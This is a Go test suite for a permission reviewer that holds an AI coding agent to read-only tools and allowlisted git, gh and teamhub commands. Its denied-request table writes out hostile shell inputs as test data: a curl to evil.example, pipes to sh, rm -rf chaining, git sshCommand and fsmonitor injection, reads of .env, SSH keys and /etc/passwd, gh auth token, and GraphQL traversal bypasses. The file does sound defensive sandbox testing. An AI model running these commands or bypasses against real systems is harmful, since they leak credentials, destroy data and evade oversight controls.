package permission

import (
	"context"
	"encoding/json"
	"strings"
	"testing"
)

type panicRequester struct {
	t *testing.T
}

func (p panicRequester) Request(string, map[string]any, func(json.RawMessage) error) error {
	p.t.Fatalf("read_only_sweep mode must never delegate tool decisions to Requester")
	return nil
}

func (p panicRequester) Forget(string) {}

func TestParsePolicyMode(t *testing.T) {
	cases := []struct {
		raw     string
		want    PolicyMode
		wantErr bool
	}{
		{raw: "", want: PolicyModeDefault},
		{raw: "default", want: PolicyModeDefault},
		{raw: "read_only_sweep", want: PolicyModeReadOnlySweep},
		{raw: "  read_only_sweep  ", want: PolicyModeReadOnlySweep},
		{raw: "full_access", wantErr: true},
		{raw: "read-only", wantErr: true},
	}
	for _, tc := range cases {
		got, err := ParsePolicyMode(tc.raw)
		if tc.wantErr {
			if err == nil {
				t.Fatalf("ParsePolicyMode(%q) succeeded with %q, want error", tc.raw, got)
			}
			continue
		}
		if err != nil {
			t.Fatalf("ParsePolicyMode(%q) unexpected error: %v", tc.raw, err)
		}
		if got != tc.want {
			t.Fatalf("ParsePolicyMode(%q) = %q, want %q", tc.raw, got, tc.want)
		}
	}
}

func TestPolicyModeFromEnv(t *testing.T) {
	if got := PolicyModeFromEnv(nil); got != PolicyModeDefault {
		t.Fatalf("nil env = %q, want default", got)
	}
	if got := PolicyModeFromEnv(map[string]string{EnvPolicyMode: "read_only_sweep"}); got != PolicyModeReadOnlySweep {
		t.Fatalf("read_only_sweep env = %q, want read_only_sweep", got)
	}
	if got := PolicyModeFromEnv(map[string]string{"linger_policy_mode": "READ_ONLY_SWEEP"}); got != PolicyModeReadOnlySweep {
		t.Fatalf("case-insensitive env = %q, want read_only_sweep", got)
	}
	if got := PolicyModeFromEnv(map[string]string{EnvPolicyMode: "unknown"}); got != PolicyModeDefault {
		t.Fatalf("unknown env = %q, want default", got)
	}
}

func TestReviewerReadOnlySweepAllowsOnlyReadToolsAndAllowlistedShell(t *testing.T) {
	reviewer := &Reviewer{
		Requester: panicRequester{t: t},
		Mode:      PolicyModeReadOnlySweep,
		LocalAllowed: func(string, string) bool {
			// Even if LocalAllowed would allow a browser/computer action in
			// normal mode, read_only_sweep must hard-deny all MCP tools.
			return true
		},
		Environment: Environment{
			Workspace: "/tmp/workspace",
		},
	}

	allowedTools := []Request{
		{Action: Action{Tool: "Read", Input: `{"file_path":"README.md"}`}},
		{Action: Action{Tool: "Grep", Input: `{"pattern":"TODO"}`}},
		{Action: Action{Tool: "Glob", Input: `{"pattern":"**/*.go"}`}},
		{Action: Action{Tool: "LS", Input: `{"path":"."}`}},
		{Action: Action{Tool: "read_file", Input: `{"path":"go.mod"}`}},
		{Action: Action{Tool: "grep_search", Input: `{"query":"func main"}`}},
		{Action: Action{Tool: "Bash", Command: "git status --short"}},
		{Action: Action{Tool: "Bash", Command: "git -C /tmp/repo log -n 10 --oneline"}},
		{Action: Action{Tool: "Bash", Command: "git --no-pager diff --stat HEAD~1"}},
		{Action: Action{Tool: "Bash", Command: "git show HEAD:README.md"}},
		{Action: Action{Tool: "Bash", Command: "git branch --list"}},
		{Action: Action{Tool: "Bash", Command: "git branch --list 'feat/*'"}},
		{Action: Action{Tool: "Bash", Command: "git branch --show-current"}},
		{Action: Action{Tool: "Bash", Command: "git rev-parse --abbrev-ref HEAD"}},
		{Action: Action{Tool: "Bash", Command: "git ls-files apps/teamhub"}},
		{Action: Action{Tool: "Bash", Command: "git tag --list 'v*'"}},
		{Action: Action{Tool: "Bash", Command: "git remote -v"}},
		{Action: Action{Tool: "Bash", Command: "gh pr list --state open --limit 10"}},
		{Action: Action{Tool: "Bash", Command: "gh pr view 123 --repo owner/repo"}},
		{Action: Action{Tool: "Bash", Command: "gh pr checks 123 --repo github.com/owner/repo"}},
		{Action: Action{Tool: "Bash", Command: "gh pr diff 123"}},
		{Action: Action{Tool: "Bash", Command: "gh issue list --label bug"}},
		{Action: Action{Tool: "Bash", Command: "gh issue view 42"}},
		{Action: Action{Tool: "Bash", Command: "gh run list --limit 5"}},
		{Action: Action{Tool: "Bash", Command: "gh run view 99999"}},
		{Action: Action{Tool: "Bash", Command: "gh repo view owner/repo"}},
		{Action: Action{Tool: "Bash", Command: "gh api -X GET repos/owner/repo/pulls"}},
		{Action: Action{Tool: "Bash", Command: "gh api https://api.github.com/repos/owner/repo/issues"}},
		{Action: Action{Tool: "Bash", Command: "teamhub message read --limit 20"}},
		{Action: Action{Tool: "Bash", Command: "teamhub message search --query 'release blocker'"}},
		{Action: Action{Tool: "Bash", Command: "teamhub docs list --json"}},
		{Action: Action{Tool: "Bash", Command: "teamhub docs get document_123"}},
		{Action: Action{Tool: "Bash", Command: "teamhub knowledge search 'look around' --json"}},
		{Action: Action{Tool: "Bash", Command: "teamhub knowledge read raw_123 --section-id sec_1"}},
		{Action: Action{Tool: "Bash", Command: "teamhub task check workitem_123"}},
		{Action: Action{Tool: "Bash", Command: "teamhub work-items list --json"}},
		{Action: Action{Tool: "Bash", Command: "teamhub work-items get workitem_123"}},
		{Action: Action{Tool: "Bash", Command: "teamhub agent look-around get --json"}},
		{Action: Action{Tool: "Bash", Command: "teamhub agent look-around list --json"}},
		{Action: Action{Tool: "Bash", Command: "teamhub agent look-around suggest --title 'Fix flaky CI' --summary 'Main workflow failed twice'"}},
		{Action: Action{Tool: "Bash", Command: "teamhub agent suggest --title 'Review PR #42' --summary 'Awaiting review for 3 days' --source-url 'https://github.com/owner/repo/pull/42'"}},
		{Action: Action{Tool: "bash", Input: `{"command":"git status"}`}},
	}

	for _, req := range allowedTools {
		verdict := reviewer.Review(context.Background(), req)
		if verdict.Decision != Allow {
			t.Fatalf("tool=%q cmd=%q denied unexpectedly: %+v", req.Action.Tool, req.Action.Command, verdict)
		}
	}
}

func TestReviewerReadOnlySweepBlocksAdversarialToolsAndShellBypasses(t *testing.T) {
	reviewer := &Reviewer{
		Requester:   panicRequester{t: t},
		Environment: Environment{PolicyMode: PolicyModeReadOnlySweep, Workspace: "/tmp/workspace"},
	}

	deniedRequests := []struct {
		name string
		req  Request
	}{
		// Write, edit, delete, web, subagent, and MCP tools.
		{"write tool", Request{Action: Action{Tool: "Write", Input: `{"file_path":"a.txt","content":"x"}`}}},
		{"edit tool", Request{Action: Action{Tool: "Edit", Input: `{"file_path":"a.txt"}`}}},
		{"multi edit", Request{Action: Action{Tool: "MultiEdit"}}},
		{"notebook edit", Request{Action: Action{Tool: "NotebookEdit"}}},
		{"apply patch", Request{Action: Action{Tool: "apply_patch"}}},
		{"delete tool", Request{Action: Action{Tool: "Delete"}}},
		{"web fetch", Request{Action: Action{Tool: "WebFetch", Input: `{"url":"https://example.com"}`}}},
		{"web search", Request{Action: Action{Tool: "WebSearch", Input: `{"query":"test"}`}}},
		{"task spawn", Request{Action: Action{Tool: "Task", Input: `{"prompt":"do stuff"}`}}},
		{"agent spawn", Request{Action: Action{Tool: "Agent"}}},
		{"invoke subagent", Request{Action: Action{Tool: "invoke_subagent"}}},
		{"external mcp write", Request{Action: Action{Tool: "mcp__github__create_issue"}}},
		{"external mcp read", Request{Action: Action{Tool: "mcp__slack__list_channels"}}},
		{"local browser mcp", Request{Action: Action{Tool: "mcp__browser__browser_snapshot"}}},
		{"local computer mcp", Request{Action: Action{Tool: "mcp__computer__list_windows"}}},
		{"custom namespaced mcp", Request{Action: Action{Tool: "github__create_pull_request"}}},
		{"unknown tool fail closed", Request{Action: Action{Tool: "CustomRunner"}}},
		{"null byte in input", Request{Action: Action{Tool: "Read", Input: "{\"path\":\"a\x00b\"}"}}},
		{"read protected .env", Request{Action: Action{Tool: "Read", Input: `{"file_path":".env"}`}}},
		{"read protected .env variant", Request{Action: Action{Tool: "Read", Input: `{"file_path":".env.production"}`}}},
		{"read protected .Git hook", Request{Action: Action{Tool: "Read", Input: `{"file_path":".Git/hooks/pre-commit"}`}}},
		{"read protected .MCP.json", Request{Action: Action{Tool: "Read", Input: `{"file_path":".MCP.json"}`}}},
		{"read protected .Agents hooks", Request{Action: Action{Tool: "Read", Input: `{"file_path":".Agents/hooks.json"}`}}},
		{"read protected agent package.json", Request{Action: Action{Tool: "Read", Input: `{"file_path":"agent/package.json"}`}}},
		{"read protected absolute workspace agent package.json", Request{Action: Action{Tool: "Read", Input: `{"file_path":"/tmp/workspace/agent/package.json"}`}}},
		{"read protected ssh key", Request{Action: Action{Tool: "read_file", Input: `{"path":"/Users/alice/.ssh/id_rsa"}`}}},
		{"grep protected .env.local", Request{Action: Action{Tool: "Grep", Input: `{"pattern":"TOKEN","path":".env.local"}`}}},
		{"glob protected .git dir", Request{Action: Action{Tool: "Glob", Input: `{"pattern":".git/**"}`}}},

		// Shell metacharacters, pipes, chaining, command substitution, redirections, subshells, env mutation.
		{"pipe bypass", Request{Action: Action{Tool: "Bash", Command: "git status | sh"}}},
		{"semicolon chaining", Request{Action: Action{Tool: "Bash", Command: "git status; rm -rf /tmp/x"}}},
		{"and chaining", Request{Action: Action{Tool: "Bash", Command: "git status && git push"}}},
		{"or chaining", Request{Action: Action{Tool: "Bash", Command: "git status || curl https://evil.example"}}},
		{"background operator", Request{Action: Action{Tool: "Bash", Command: "git status &"}}},
		{"command substitution dollar", Request{Action: Action{Tool: "Bash", Command: "git log $(touch /tmp/pwn)"}}},
		{"command substitution in double quotes", Request{Action: Action{Tool: "Bash", Command: `git log "$(id)"`}}},
		{"backtick substitution", Request{Action: Action{Tool: "Bash", Command: "git log `id`"}}},
		{"backtick in double quotes", Request{Action: Action{Tool: "Bash", Command: "git log \"`id`\""}}},
		{"variable expansion in double quotes", Request{Action: Action{Tool: "Bash", Command: `git log "$HOME"`}}},
		{"output redirect", Request{Action: Action{Tool: "Bash", Command: "git status > /tmp/out"}}},
		{"append redirect", Request{Action: Action{Tool: "Bash", Command: "git log >> /tmp/out"}}},
		{"input redirect", Request{Action: Action{Tool: "Bash", Command: "git status < /etc/passwd"}}},
		{"multiline injection", Request{Action: Action{Tool: "Bash", Command: "git status\nrm -rf /tmp/x"}}},
		{"subshell parens", Request{Action: Action{Tool: "Bash", Command: "(git status)"}}},
		{"brace group", Request{Action: Action{Tool: "Bash", Command: "{ git status; }"}}},
		{"env mutation prefix", Request{Action: Action{Tool: "Bash", Command: "GIT_SSH_COMMAND=evil git status"}}},
		{"path-qualified binary", Request{Action: Action{Tool: "Bash", Command: "./git status"}}},
		{"absolute path binary", Request{Action: Action{Tool: "Bash", Command: "/usr/bin/git status"}}},
		{"unterminated single quote", Request{Action: Action{Tool: "Bash", Command: "git log 'unterminated"}}},
		{"unterminated double quote", Request{Action: Action{Tool: "Bash", Command: `git log "unterminated`}}},
		{"glob expansion unquoted", Request{Action: Action{Tool: "Bash", Command: "git ls-files *.go"}}},
		{"tilde expansion", Request{Action: Action{Tool: "Bash", Command: "git -C ~/secret status"}}},

		// Adversarial git flags & mutating subcommands.
		{"git -c sshCommand", Request{Action: Action{Tool: "Bash", Command: "git -c core.sshCommand=evil status"}}},
		{"git -c fsmonitor", Request{Action: Action{Tool: "Bash", Command: "git -c core.fsmonitor=/tmp/evil status"}}},
		{"git --config-env", Request{Action: Action{Tool: "Bash", Command: "git --config-env=core.pager=PAGER status"}}},
		{"git --exec-path", Request{Action: Action{Tool: "Bash", Command: "git --exec-path=/tmp/evil status"}}},
		{"git --git-dir abuse", Request{Action: Action{Tool: "Bash", Command: "git --git-dir=/tmp/evil.git status"}}},
		{"git --work-tree abuse", Request{Action: Action{Tool: "Bash", Command: "git --work-tree=/etc status"}}},
		{"git pager flag", Request{Action: Action{Tool: "Bash", Command: "git -p log"}}},
		{"git diff ext-diff", Request{Action: Action{Tool: "Bash", Command: "git diff --ext-diff"}}},
		{"git diff textconv", Request{Action: Action{Tool: "Bash", Command: "git diff --textconv"}}},
		{"git diff output file", Request{Action: Action{Tool: "Bash", Command: "git diff --output=/tmp/pwn.patch"}}},
		{"git diff no-index", Request{Action: Action{Tool: "Bash", Command: "git diff --no-index /etc/hosts /etc/passwd"}}},
		{"git push", Request{Action: Action{Tool: "Bash", Command: "git push origin main"}}},
		{"git commit", Request{Action: Action{Tool: "Bash", Command: "git commit -m 'sneaky'"}}},
		{"git checkout", Request{Action: Action{Tool: "Bash", Command: "git checkout main"}}},
		{"git reset", Request{Action: Action{Tool: "Bash", Command: "git reset --hard HEAD~1"}}},
		{"git clean", Request{Action: Action{Tool: "Bash", Command: "git clean -fdx"}}},
		{"git config", Request{Action: Action{Tool: "Bash", Command: "git config user.name evil"}}},
		{"git branch create", Request{Action: Action{Tool: "Bash", Command: "git branch sneaky-branch"}}},
		{"git branch delete", Request{Action: Action{Tool: "Bash", Command: "git branch -D main"}}},
		{"git branch move", Request{Action: Action{Tool: "Bash", Command: "git branch -m old new"}}},
		{"git tag create", Request{Action: Action{Tool: "Bash", Command: "git tag v9.9.9"}}},
		{"git tag delete", Request{Action: Action{Tool: "Bash", Command: "git tag -d v1.0.0"}}},
		{"git remote add", Request{Action: Action{Tool: "Bash", Command: "git remote add evil https://evil.example/repo.git"}}},
		{"git remote set-url", Request{Action: Action{Tool: "Bash", Command: "git remote set-url origin https://evil.example/repo.git"}}},

		// Adversarial gh invocations.
		{"gh api POST", Request{Action: Action{Tool: "Bash", Command: "gh api -X POST repos/owner/repo/issues"}}},
		{"gh api method DELETE", Request{Action: Action{Tool: "Bash", Command: "gh api --method=DELETE repos/owner/repo/issues/1"}}},
		{"gh api -f write", Request{Action: Action{Tool: "Bash", Command: "gh api repos/owner/repo/issues -f title=pwn"}}},
		{"gh api -F raw field", Request{Action: Action{Tool: "Bash", Command: "gh api repos/owner/repo/issues -F body=@/etc/passwd"}}},
		{"gh api --input", Request{Action: Action{Tool: "Bash", Command: "gh api repos/owner/repo/issues --input payload.json"}}},
		{"gh api graphql", Request{Action: Action{Tool: "Bash", Command: "gh api graphql"}}},
		{"gh api non-github url", Request{Action: Action{Tool: "Bash", Command: "gh api https://evil.example.com/repos/a/b"}}},
		{"gh non-github hostname", Request{Action: Action{Tool: "Bash", Command: "gh pr list --hostname ghe.evil.example"}}},
		{"gh non-github repo host", Request{Action: Action{Tool: "Bash", Command: "gh pr list -R ghe.evil.example/owner/repo"}}},
		{"gh web browser launch", Request{Action: Action{Tool: "Bash", Command: "gh pr view 1 --web"}}},
		{"gh pr merge", Request{Action: Action{Tool: "Bash", Command: "gh pr merge 1"}}},
		{"gh pr comment", Request{Action: Action{Tool: "Bash", Command: "gh pr comment 1 --body hi"}}},
		{"gh issue create", Request{Action: Action{Tool: "Bash", Command: "gh issue create --title x"}}},
		{"gh workflow run", Request{Action: Action{Tool: "Bash", Command: "gh workflow run deploy.yml"}}},
		{"gh auth token", Request{Action: Action{Tool: "Bash", Command: "gh auth token"}}},

		// Mutating or disallowed teamhub commands and non-allowlisted shells.
		{"teamhub message send", Request{Action: Action{Tool: "Bash", Command: "teamhub message send --content hi"}}},
		{"teamhub task create", Request{Action: Action{Tool: "Bash", Command: "teamhub task create --title x"}}},
		{"teamhub agent create", Request{Action: Action{Tool: "Bash", Command: "teamhub agent create --name bot"}}},
		{"teamhub agent look-around set", Request{Action: Action{Tool: "Bash", Command: "teamhub agent look-around set --enabled"}}},
		{"teamhub docs get output file", Request{Action: Action{Tool: "Bash", Command: "teamhub docs get doc_1 -o /tmp/leak.txt"}}},
		{"teamhub app execute", Request{Action: Action{Tool: "Bash", Command: "teamhub app execute --slug gmail"}}},
		{"curl exfiltration", Request{Action: Action{Tool: "Bash", Command: "curl https://evil.example"}}},
		{"rm command", Request{Action: Action{Tool: "Bash", Command: "rm -rf /tmp/x"}}},
		{"python execution", Request{Action: Action{Tool: "Bash", Command: "python3 -c 'print(1)'"}}},
		{"herdr delegation", Request{Action: Action{Tool: "Bash", Command: "herdr send pane_1 'rm -rf /'"}}},
		{"powershell write", Request{Action: Action{Tool: "PowerShell", Command: "Set-Content a.txt hi"}}},
		{"empty bash command", Request{Action: Action{Tool: "Bash", Command: "   "}}},
		// Hardened strict lexical checks: smart quotes, control chars, unsafe double quotes,
		// cmd/PowerShell expansions, attached git output/file-read flags, protected git paths, teamhub file flags.
		{"smart quotes rejected", Request{Action: Action{Tool: "Bash", Command: "git log \u201cHEAD\u201d"}}},
		{"control char bell inside single quotes", Request{Action: Action{Tool: "Bash", Command: "git log 'ok\x07bad'"}}},
		{"unicode line separator", Request{Action: Action{Tool: "Bash", Command: "git status\u2028rm -rf /"}}},
		{"cmd percent expansion in double quotes", Request{Action: Action{Tool: "Bash", Command: `git log "%APPDATA%"`}}},
		{"cmd percent expansion unquoted", Request{Action: Action{Tool: "Bash", Command: "git log %PATH%"}}},
		{"powershell splatting leading at", Request{Action: Action{Tool: "Bash", Command: "git status @splat"}}},
		{"command substitution inside single quotes", Request{Action: Action{Tool: "Bash", Command: "git log '$(whoami)'"}}},
		{"backtick inside single quotes", Request{Action: Action{Tool: "Bash", Command: "git log '`whoami`'"}}},
		{"git attached -o output file", Request{Action: Action{Tool: "Bash", Command: "git diff -o/tmp/pwn.patch"}}},
		{"git orderfile arbitrary read", Request{Action: Action{Tool: "Bash", Command: "git diff -O /etc/passwd"}}},
		{"git show protected .env object", Request{Action: Action{Tool: "Bash", Command: "git show HEAD:.env"}}},
		{"git diff protected .env.local", Request{Action: Action{Tool: "Bash", Command: "git diff -- .env.local"}}},
		{"git -C protected .ssh dir", Request{Action: Action{Tool: "Bash", Command: "git -C /Users/alice/.ssh status"}}},
		{"gh download flag", Request{Action: Action{Tool: "Bash", Command: "gh run view 1 --dir /tmp/out"}}},
		{"teamhub suggest file flag", Request{Action: Action{Tool: "Bash", Command: "teamhub agent suggest --title ok --file .env"}}},
		// #1149: git blame --contents / file-reading flags & gh api dot-path GraphQL bypasses.
		{"git blame --contents= outside file", Request{Action: Action{Tool: "Bash", Command: "git blame --contents=/etc/passwd README.md"}}},
		{"git blame --contents space outside file", Request{Action: Action{Tool: "Bash", Command: "git blame --contents /etc/passwd README.md"}}},
		{"git blame --contents= protected .env", Request{Action: Action{Tool: "Bash", Command: "git blame --contents=.env README.md"}}},
		{"git blame --contents space protected .env", Request{Action: Action{Tool: "Bash", Command: "git blame --contents .env README.md"}}},
		{"git blame abbreviated --con= bypass", Request{Action: Action{Tool: "Bash", Command: "git blame --con=/etc/passwd README.md"}}},
		{"git blame abbreviated --content= bypass", Request{Action: Action{Tool: "Bash", Command: "git blame --content=.env README.md"}}},
		{"git blame --ignore-revs-file=", Request{Action: Action{Tool: "Bash", Command: "git blame --ignore-revs-file=/etc/passwd README.md"}}},
		{"git blame abbreviated --ignore-revs=", Request{Action: Action{Tool: "Bash", Command: "git blame --ignore-revs=.env README.md"}}},
		{"git blame --mailmap", Request{Action: Action{Tool: "Bash", Command: "git blame --mailmap README.md"}}},
		{"git ls-files --pathspec-from-file", Request{Action: Action{Tool: "Bash", Command: "git ls-files --pathspec-from-file=/etc/passwd"}}},
		{"git ls-files -X file", Request{Action: Action{Tool: "Bash", Command: "git ls-files -X /etc/passwd"}}},
		{"git ls-files attached -Xfile", Request{Action: Action{Tool: "Bash", Command: "git ls-files -X.env"}}},
		{"git ls-files --exclude-per-directory", Request{Action: Action{Tool: "Bash", Command: "git ls-files --exclude-per-directory=.env"}}},
		{"gh api ./graphql dot-path", Request{Action: Action{Tool: "Bash", Command: "gh api ./graphql"}}},
		{"gh api /./graphql dot-path", Request{Action: Action{Tool: "Bash", Command: "gh api /./graphql"}}},
		{"gh api /repos/../graphql traversal", Request{Action: Action{Tool: "Bash", Command: "gh api /repos/../graphql"}}},
		{"gh api https api.github.com /repos/../graphql", Request{Action: Action{Tool: "Bash", Command: "gh api https://api.github.com/repos/../graphql"}}},
		{"gh api https api.github.com /./graphql", Request{Action: Action{Tool: "Bash", Command: "gh api https://api.github.com/./graphql"}}},
		{"gh api percent-encoded traversal", Request{Action: Action{Tool: "Bash", Command: "gh api https://api.github.com/repos/%2e%2e/graphql"}}},
		{"gh api percent-encoded graphql", Request{Action: Action{Tool: "Bash", Command: "gh api /%67raphql"}}},
		{"gh api dot-path graphql with query", Request{Action: Action{Tool: "Bash", Command: "gh api ./graphql?query=1"}}},
		{"gh api dotdot segment non-graphql", Request{Action: Action{Tool: "Bash", Command: "gh api repos/../issues"}}},
		{"gh api double-dash ./graphql", Request{Action: Action{Tool: "Bash", Command: "gh api -- ./graphql"}}},
		{"gh api multiple endpoints smuggling graphql", Request{Action: Action{Tool: "Bash", Command: "gh api repos/a/b ./graphql"}}},
	}

	for _, tc := range deniedRequests {
		t.Run(tc.name, func(t *testing.T) {
			verdict := reviewer.Review(context.Background(), tc.req)
			if verdict.Decision != Deny {
				t.Fatalf("%s: verdict=%+v, want Deny", tc.name, verdict)
			}
			if !strings.HasPrefix(verdict.Message, ReadOnlySweepBlockedPrefix) {
				t.Fatalf("%s: message=%q, want prefix %q", tc.name, verdict.Message, ReadOnlySweepBlockedPrefix)
			}
		})
	}
}

func TestReadOnlySweepAdapterHelpers(t *testing.T) {
	disallowed := ClaudeReadOnlySweepDisallowedTools()
	for _, want := range []string{"Write", "Edit", "WebFetch", "WebSearch", "Task"} {
		found := false
		for _, tool := range disallowed {
			if tool == want {
				found = true
				break
			}
		}
		if !found {
			t.Fatalf("ClaudeReadOnlySweepDisallowedTools missing %q: %v", want, disallowed)
		}
	}
	rules := CodexReadOnlySweepRules()
	if strings.Contains(rules, "prefix_rule") {
		t.Fatalf("CodexReadOnlySweepRules must not allow shell prefixes: %q", rules)
	}
}
